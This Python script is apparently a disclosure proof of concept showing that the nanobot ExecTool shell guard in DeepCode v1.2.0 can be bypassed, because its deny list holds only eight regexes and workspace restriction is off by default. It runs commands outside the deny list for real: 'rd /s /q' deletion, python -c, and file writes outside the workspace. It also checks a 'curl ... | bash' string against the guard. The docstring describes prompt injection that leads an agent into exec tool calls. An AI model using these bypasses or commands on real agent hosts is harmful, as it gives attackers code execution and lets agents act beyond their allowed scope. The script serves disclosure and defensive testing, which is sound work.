#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
PoC — DeepCode v1.2.0 nanobot ExecTool safety-guard bypass leading to arbitrary command execution (dynamic exploitation)
=========================================================================================
CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
(companion weakness from the same root cause: CWE-184: Incomplete List of Disallowed Inputs)

Affected product: DeepCode v1.2.0 (built-in nanobot Agent runtime, nanobot-ai 0.1.3.post5)
Affected components (code paths):
    - nanobot/nanobot/agent/tools/shell.py:60-72
        After _guard_command() returns None, ExecTool.execute() hands the
        caller command straight to await asyncio.create_subprocess_shell(command, ...)
        (:67) for interpretation by the system shell (cmd.exe on Windows) —
        no parameterization, no allowlist, no sandbox.
    - nanobot/nanobot/agent/tools/shell.py:25-34
        deny_patterns defaults to only 8 regexes (rm -rf, del /f|/q, rmdir /s,
        disk operations, dd if=, disk writes, shutdown, fork bomb); curl|bash,
        python -c, node -e, bash -c, env, whoami, rd /s /q, del /s and many
        more are not covered.
    - nanobot/nanobot/agent/tools/shell.py:21,36
        The restrict_to_workspace parameter defaults to False (signature line :21,
        assignment line :36); the tool performs no workspace restriction by default.
    - nanobot/nanobot/agent/tools/shell.py:105-135
        _guard_command() only performs 8 regex matches (:110-112); allow_patterns
        defaults to an empty list (:35, :114-116) and does not constitute an
        allowlist; the path-escape check (:118-133) runs only when
        restrict_to_workspace=True.
    - nanobot/nanobot/config/schema.py:204-209
        ToolsConfig.restrict_to_workspace defaults to False (:209), passed into
        AgentLoop via cli/commands.py, forming the default-deployment anchor.
    - nanobot/nanobot/agent/loop.py:54,67,95-101
        AgentLoop.restrict_to_workspace defaults to False (:54, :67); ExecTool is
        registered by default with this default passed through (:95-101), so the
        tool is usable as soon as the Agent starts and is not workspace-restricted.
    - nanobot/nanobot/agent/subagent.py:109-115
        Subagents likewise register ExecTool and inherit restrict_to_workspace
        (:42 default False, :113); multi-level delegation does not reduce the
        command-execution risk.

Vulnerability summary:
  The shell tool ExecTool of nanobot (the Agent runtime built into DeepCode)
  relies on an 8-regex "best-effort" deny list as its only line of defense,
  then hands the command verbatim to asyncio.create_subprocess_shell
  (cmd.exe on Windows) for interpretation. That deny list does not cover shell
  metacharacter redirection, interpreter one-liners (python -c), curl|bash,
  rd /s /q, del /s and many other equivalent dangerous commands; allow_patterns
  defaults to empty and is not an allowlist; restrict_to_workspace defaults to
  False at all three levels (tool signature, ToolsConfig, AgentLoop), so the
  path-escape check is entirely inert. As a result, any "tool call" the Agent
  receives (a normally LLM-generated exec call, or one induced by prompt
  injection) can execute arbitrary commands on the host with the nanobot
  process privileges and read/write paths outside the workspace.

Trigger conditions:
  1. Pure library import: import nanobot.agent.tools.shell.ExecTool in the
     deployment venv and instantiate it; no server, LLM, or docker needed.
  2. Default configuration: ExecTool() defaults to restrict_to_workspace=False,
     deny_patterns=8 regexes, allow_patterns=[]; no configuration change needed.
  3. Windows host: create_subprocess_shell falls to cmd.exe (rd /s /q and
     %TEMP% redirection are cmd syntax; the script automatically switches to
     an equivalent vector on POSIX platforms).
  4. Real remote chain: once the management plane enables at least one chat
     channel (all disabled by default), an attacker goes chat message ->
     Agent Loop -> LLM producing an exec tool call; the gateway listens on
     0.0.0.0:18790 by default, so remote reachability triggers it. The local
     CLI/process_direct or direct tool-call path is always available and is
     not limited by the chat-channel switches.

Impact:
  - Arbitrary command execution (with nanobot process privileges): read/write
    of any path outside the workspace, outbound downloads, file deletion;
    remotely triggerable when a chat channel is reachable.
  - The "safety guard" provides a false sense of security: a handful of
    keywords are blocked while equivalent dangerous commands execute directly.

Verification logic (dynamic exploitation: default-value assertions -> guard
control group -> real execution of an off-deny-list command -> marker
evidence outside the workspace -> dispatch via the Agent registration surface
-> cleanup back to zero):
  [PREREQ]  Dynamically import nanobot and read the package version; confirm
            ExecTool comes from the audited source implementation; assert that
            the config layer ToolsConfig.restrict_to_workspace defaults to False.
  [STEP 1]  Assert tool defaults: deny_patterns==8, restrict_to_workspace is False,
            allow_patterns==[]; construct a default AgentLoop (stub provider, no
            LLM/network) and confirm the exec tool is registered by default with
            restriction off.
  [STEP 2]  Baseline: the marker does not exist before the attack; create the
            workspace sandbox and the destruction-test directory.
  [STEP 3]  Guard control group: rm -rf and rmdir /s /q are blocked (deny-list
            effective surface); rd /s /q, python -c, echo redirection, and
            curl|bash all return None (allowed through).
  [STEP 4]  Dynamic exploitation: actually execute off-deny-list commands via
            ExecTool.execute — redirection writes a marker outside the workspace
            (content POC_EXECUTED); rd /s /q deletes the test directory;
            python -c returns interpreter output; then dispatch a command through
            the AgentLoop ToolRegistry.execute("exec") (same path as an LLM tool call).
  [STEP 5]  Confirm the marker lies outside the sandbox workspace (proof that
            restrict_to_workspace is off by default).
  [STEP 6]  Clean up the marker / sandbox / test directory / agent temporary
            workspace; the environment is back to zero.

Test environment:
  - Windows 11 (cmd.exe); DeepCode v1.2.0 deployed runtime venv (nanobot
    installed editable)
  - nanobot-ai 0.1.3.post5 (nanobot.__version__ = 0.1.0)
  - No server / no LLM / no network / no docker needed

Usage:
  python PoC.py
  (use an interpreter that can import nanobot; in the deployment environment
  use the deployment venv's python.exe)
"""

import asyncio
import importlib.metadata as md
import os
import pathlib
import shutil
import sys
import tempfile
import warnings

warnings.filterwarnings("ignore")  # suppress harmless warnings such as pydantic_settings

# Defense: if the current/script directory contains a same-named module (e.g. json.py),
# it would shadow the standard library or the target module. This script depends on
# the standard library + the installed nanobot; popping the empty path/current
# directory does not affect its own imports.
try:
    if sys.path and (
        sys.path[0] == ""
        or os.path.abspath(sys.path[0]) == os.path.abspath(os.getcwd())
    ):
        sys.path.pop(0)
except Exception:
    pass

IS_WIN = os.name == "nt"

# ============ Neutral naming (carries no internal IDs / host-specific info) ============
TEMP_ROOT = tempfile.gettempdir()
MARKER = os.path.join(TEMP_ROOT, "poc_marker.txt")
MARKER_DISPLAY = r"<TEMP>\poc_marker.txt"
MARKER_CONTENT = "POC_EXECUTED"

# ANSI colors (terminal output styling, consistent with the existing PoCs)
C = {
    "cyan": "\033[1;36m",
    "yellow": "\033[1;33m",
    "green": "\033[92m",
    "red": "\033[91m",
    "reset": "\033[0m",
}

PASSED = 0
FAILED = 0


def check(name: str, condition: bool, detail: str = "") -> None:
    """Record the result of a single check, printed as [PASS] / [FAIL] (green/red)."""
    global PASSED, FAILED
    if condition:
        PASSED += 1
        print(f"  {C['green']}[PASS]{C['reset']} {name}  {detail}")
    else:
        FAILED += 1
        print(f"  {C['red']}[FAIL]{C['reset']} {name}  {detail}")


def section(title: str) -> None:
    """Print a yellow step title."""
    print(f"\n{C['yellow']}{title}{C['reset']}")


def neutral(text) -> str:
    """Replace host temp/home directories in output with neutral placeholders to avoid
    showing host-absolute paths."""
    s = str(text)
    try:
        s = s.replace(TEMP_ROOT, "<TEMP>")
        home = os.path.expanduser("~")
        if home:
            s = s.replace(home, "<HOME>")
    except Exception:
        pass
    return s


def banner() -> None:
    """Print a cyan title banner."""
    print(C["cyan"] + "=" * 68 + C["reset"])
    print(C["cyan"] + "  DeepCode v1.2.0 (built-in nanobot Agent runtime)")
    print("  ExecTool safety-guard bypass -> arbitrary command execution")
    print("  (dynamic exploitation PoC: off-deny-list commands really execute via the system shell with default configuration)")
    print(C["cyan"] + "=" * 68 + C["reset"])
    print()


def summary_and_exit() -> None:
    """Print the summary and exit according to the result."""
    print()
    print(C["cyan"] + "=" * 68 + C["reset"])
    print(f"{C['cyan']}  Result: {PASSED} passed / {FAILED} failed{C['reset']}")
    print(C["cyan"] + "=" * 68 + C["reset"])
    if FAILED == 0:
        print(f"  {C['green']}*** Vulnerability confirmed: ExecTool does not restrict the workspace by default and the deny list is only 8 regexes; "
              f"off-deny-list commands execute via the system shell -> arbitrary command execution holds ***{C['reset']}")
        sys.exit(0)
    else:
        print(f"  {C['red']}*** Verification failed: some steps did not pass ***{C['reset']}")
        sys.exit(1)


banner()

# ============ PREREQ: environment and version ============
section("[PREREQ] Environment and version checks")
print("  Target: nanobot ExecTool.execute (agent shell tool)")
try:
    import nanobot
    from nanobot.agent.tools.shell import ExecTool
    import nanobot.agent.tools.shell as shell_mod

    check("target package nanobot importable", True, f"module={neutral(nanobot.__file__)}")
except Exception as e:
    check("target package nanobot importable", False, f"{type(e).__name__}: {e}")
    print("\n[ABORT] Cannot import nanobot; run this PoC in a deployment venv where nanobot is installed.")
    summary_and_exit()

attr_ver = getattr(nanobot, "__version__", None)
try:
    meta_ver = md.version("nanobot-ai")
except Exception:
    meta_ver = None
check(
    "nanobot package version readable at runtime",
    bool(attr_ver or meta_ver),
    f"__version__={attr_ver} | nanobot-ai=={meta_ver}",
)

shell_path = os.path.abspath(shell_mod.__file__)
check(
    "ExecTool implementation sourced from the audited code (nanobot/agent/tools/shell.py)",
    os.path.exists(shell_path)
    and shell_path.endswith(os.path.join("nanobot", "agent", "tools", "shell.py")),
    "nanobot/agent/tools/shell.py",
)

try:
    from nanobot.config.schema import ToolsConfig

    check(
        "config-layer ToolsConfig.restrict_to_workspace defaults to False",
        ToolsConfig().restrict_to_workspace is False,
        "schema.py:209 default deployment anchor",
    )
except Exception as e:
    check(
        "config-layer ToolsConfig.restrict_to_workspace defaults to False",
        False,
        f"{type(e).__name__}: {e}",
    )

# ============ STEP 1: defaults and the default registration surface ============
section("[STEP 1] Default-value assertions and the default registration surface")

tool = ExecTool()
check(
    "deny_patterns defaults to 8 regexes (deny-list surface)",
    len(tool.deny_patterns) == 8,
    f"len={len(tool.deny_patterns)}",
)
check(
    "restrict_to_workspace defaults to False (no workspace restriction)",
    tool.restrict_to_workspace is False,
    f"value={tool.restrict_to_workspace!r}",
)
check(
    "allow_patterns defaults to an empty list (not an allowlist)",
    tool.allow_patterns == [],
    f"value={tool.allow_patterns!r}",
)

# Construct a default AgentLoop (stub provider, only to verify the registration/dispatch
# path; no LLM/network calls are made)
AGENT_WS = tempfile.mkdtemp(prefix="poc_dir_ws_")
loop_obj = None
agent_tool = None
agent_err = ""
try:
    from nanobot.agent.loop import AgentLoop
    from nanobot.bus.queue import MessageBus
    from nanobot.providers.base import LLMProvider, LLMResponse

    class _StubProvider(LLMProvider):
        """Placeholder provider used only to construct the AgentLoop; chat() makes no network calls."""

        async def chat(self, messages, tools=None, model=None,
                       max_tokens=4096, temperature=0.7):
            return LLMResponse(content="stub")

        def get_default_model(self):
            return "stub-model"

    loop_obj = AgentLoop(
        bus=MessageBus(),
        provider=_StubProvider(),
        workspace=pathlib.Path(AGENT_WS),
    )
    agent_tool = loop_obj.tools.get("exec")
except Exception as e:
    agent_err = f"{type(e).__name__}: {e}"

check(
    "AgentLoop registers the exec tool on default construction (no switch needed)",
    isinstance(agent_tool, ExecTool),
    neutral(agent_err) if agent_err else f"tool={type(agent_tool).__name__}",
)
check(
    "the default-registered exec tool has restrict_to_workspace=False",
    isinstance(agent_tool, ExecTool) and agent_tool.restrict_to_workspace is False,
    neutral(agent_err) if agent_err else f"working_dir={neutral(getattr(agent_tool, 'working_dir', None))}",
)

# ============ STEP 2: baseline (create the sandbox and the test directory) ============
section("[STEP 2] Baseline: no evidence before the attack")
SANDBOX = tempfile.mkdtemp(prefix="poc_dir_")
VICTIM = os.path.join(SANDBOX, "victim_dir")
os.makedirs(VICTIM, exist_ok=True)
with open(os.path.join(VICTIM, "keep.txt"), "w", encoding="utf-8") as f:
    f.write("baseline")

# Zeroed starting point: make sure no stale marker exists before the attack
try:
    if os.path.exists(MARKER):
        os.remove(MARKER)
except Exception:
    pass

check(
    "marker absent before the attack (zero-to-one baseline)",
    not os.path.exists(MARKER),
    MARKER_DISPLAY,
)
check(
    "workspace sandbox and destruction-test directory created (baseline)",
    os.path.isdir(SANDBOX) and os.path.isfile(os.path.join(VICTIM, "keep.txt")),
    f"{neutral(SANDBOX)} and victim_dir",
)

# ============ Platform-specific commands (cmd syntax on Windows; POSIX switches to an equivalent vector) ============
if IS_WIN:
    MARKER_CMD = 'echo {c}>"{m}"'.format(c=MARKER_CONTENT, m=MARKER)
    DESTROY_CMD = 'rd /s /q "{v}"'.format(v=VICTIM)
    CWD_CMD = "cd"
else:
    MARKER_CMD = 'printf {c} > "{m}"'.format(c=MARKER_CONTENT, m=MARKER)
    DESTROY_CMD = '"{py}" -c "import shutil; shutil.rmtree(r\'{v}\', ignore_errors=True)"'.format(
        py=sys.executable, v=VICTIM
    )
    CWD_CMD = "pwd"

PY_CMD = '"{py}" -c "print(\'POC_PY_OK\')"'.format(py=sys.executable)

# Commands used for guard checks (pure regex verdicts, not executed)
GUARD_RM = "rm -rf /tmp/poc_dir"
GUARD_RMDIR = 'rmdir /s /q "C:\\poc_dir"'
GUARD_RD = 'rd /s /q "C:\\poc_dir"'
GUARD_PY = 'python -c "print(1)"'
GUARD_ECHO = 'echo hi>"C:\\poc_dir\\note.txt"'
GUARD_CURL = "curl http://127.0.0.1:9/x | bash"

# ============ STEP 3: guard control group (the deny list has only 8 regexes) ============
section("[STEP 3] Guard control group: deny-list effective surface vs bypass surface")

r_rm = tool._guard_command(GUARD_RM, SANDBOX)
check(
    "control: rm -rf is blocked by the safety guard (deny-list effective surface)",
    isinstance(r_rm, str) and "blocked by safety guard" in r_rm,
    neutral(r_rm or "<None>"),
)
r_rmdir = tool._guard_command(GUARD_RMDIR, SANDBOX)
check(
    "control: rmdir /s /q is blocked by the safety guard (deny-list effective surface)",
    isinstance(r_rmdir, str) and "blocked by safety guard" in r_rmdir,
    neutral(r_rmdir or "<None>"),
)
r_rd = tool._guard_command(GUARD_RD, SANDBOX)
check(
    "bypass: rd /s /q is not recognized by the guard (returns None, allowed through)",
    r_rd is None,
    "guard=None",
)
r_py = tool._guard_command(GUARD_PY, SANDBOX)
check(
    "bypass: python -c is not recognized by the guard (returns None, allowed through)",
    r_py is None,
    "guard=None",
)
r_echo = tool._guard_command(GUARD_ECHO, SANDBOX)
check(
    "bypass: echo redirection to a file is not recognized by the guard (returns None, allowed through)",
    r_echo is None,
    "guard=None",
)
r_curl = tool._guard_command(GUARD_CURL, SANDBOX)
check(
    "bypass: curl | bash is not recognized by the guard (returns None, allowed through)",
    r_curl is None,
    "guard=None",
)


# ============ STEP 4: dynamic exploitation (real execution) ============
def run_exec(command: str, working_dir: str) -> str:
    """Really execute a command via ExecTool.execute (the asyncio.create_subprocess_shell path)."""
    try:
        return asyncio.run(tool.execute(command, working_dir=working_dir))
    except Exception as e:
        return f"<exception: {type(e).__name__}: {e}>"


section("[STEP 4] Dynamic exploitation: off-deny-list commands really execute")

cd_out = run_exec(CWD_CMD, SANDBOX)
check(
    "command executes in the specified working directory (cd baseline)",
    os.path.normcase(os.path.abspath(SANDBOX)) in os.path.normcase(cd_out),
    neutral(cd_out.strip()),
)

print(f"  Attack command: echo <content>>\"{MARKER_DISPLAY}\" (off-deny-list shell redirection)")
m_out = run_exec(MARKER_CMD, SANDBOX)
check(
    "off-deny-list command executed via create_subprocess_shell",
    m_out.strip() == "(no output)",
    neutral(repr(m_out)),
)

check(
    "marker written by the real command (outside the workspace)",
    os.path.exists(MARKER),
    MARKER_DISPLAY,
)
marker_content = ""
if os.path.exists(MARKER):
    with open(MARKER, encoding="utf-8", errors="replace") as f:
        marker_content = f.read().strip()
check(
    "marker content = POC_EXECUTED (command-execution evidence)",
    marker_content == MARKER_CONTENT,
    f"content={marker_content!r}",
)

print(f"  Attack command: rd /s /q \"{neutral(VICTIM)}\" (off-deny-list destructive command)")
d_out = run_exec(DESTROY_CMD, SANDBOX)
check(
    "off-deny-list destructive command executed (test directory deleted)",
    not os.path.exists(VICTIM),
    neutral(repr(d_out)),
)

print("  Attack command: python -c \"print('POC_PY_OK')\" (off-deny-list interpreter one-liner)")
p_out = run_exec(PY_CMD, SANDBOX)
check(
    "off-deny-list interpreter command python -c executes and returns output",
    "POC_PY_OK" in p_out,
    neutral(p_out.strip()),
)

# Dispatched via the AgentLoop registration surface (the same path an LLM tool call takes)
disp_out = ""
if loop_obj is not None:
    try:
        disp_out = asyncio.run(
            loop_obj.tools.execute(
                "exec", {"command": "echo AGENT_DISPATCH_OK", "working_dir": SANDBOX}
            )
        )
    except Exception as e:
        disp_out = f"<exception: {type(e).__name__}: {e}>"
check(
    "agent-registered tool executes a command via ToolRegistry dispatch (same path as an LLM tool call)",
    "AGENT_DISPATCH_OK" in disp_out,
    neutral(disp_out.strip()),
)

# ============ STEP 5: workspace escape demarcation ============
section("[STEP 5] Workspace escape proven")
marker_n = os.path.normcase(os.path.abspath(MARKER))
sandbox_n = os.path.normcase(os.path.abspath(SANDBOX))
inside = marker_n == sandbox_n or marker_n.startswith(sandbox_n + os.sep)
check(
    "marker located outside the workspace (proof restrict_to_workspace is off by default)",
    os.path.exists(MARKER) and not inside,
    f"{MARKER_DISPLAY} not inside {neutral(SANDBOX)}",
)
print(f"  >>> Command-execution evidence: {MARKER_DISPLAY} content = {marker_content!r}"
      " (written by the off-deny-list command really executed via ExecTool)")

# ============ STEP 6: cleanup ============
section("[STEP 6] Clean up test artifacts")
cleanup_errors = []
try:
    if os.path.exists(MARKER):
        os.remove(MARKER)
except Exception as e:
    cleanup_errors.append(f"marker: {e}")
try:
    if os.path.isdir(SANDBOX):
        shutil.rmtree(SANDBOX, ignore_errors=True)
except Exception as e:
    cleanup_errors.append(f"sandbox: {e}")
try:
    if os.path.isdir(AGENT_WS):
        shutil.rmtree(AGENT_WS, ignore_errors=True)
except Exception as e:
    cleanup_errors.append(f"agent_ws: {e}")

check("marker deleted", not os.path.exists(MARKER), MARKER_DISPLAY)
check(
    "workspace sandbox and destruction-test directory cleaned up",
    not os.path.exists(SANDBOX),
    neutral(SANDBOX),
)
check(
    "agent temporary workspace cleaned up",
    not os.path.exists(AGENT_WS),
    neutral(AGENT_WS),
)
check(
    "environment back to zero (no test residue)",
    not os.path.exists(MARKER)
    and not os.path.exists(SANDBOX)
    and not os.path.exists(AGENT_WS),
    "; ".join(cleanup_errors) if cleanup_errors else "",
)

summary_and_exit()
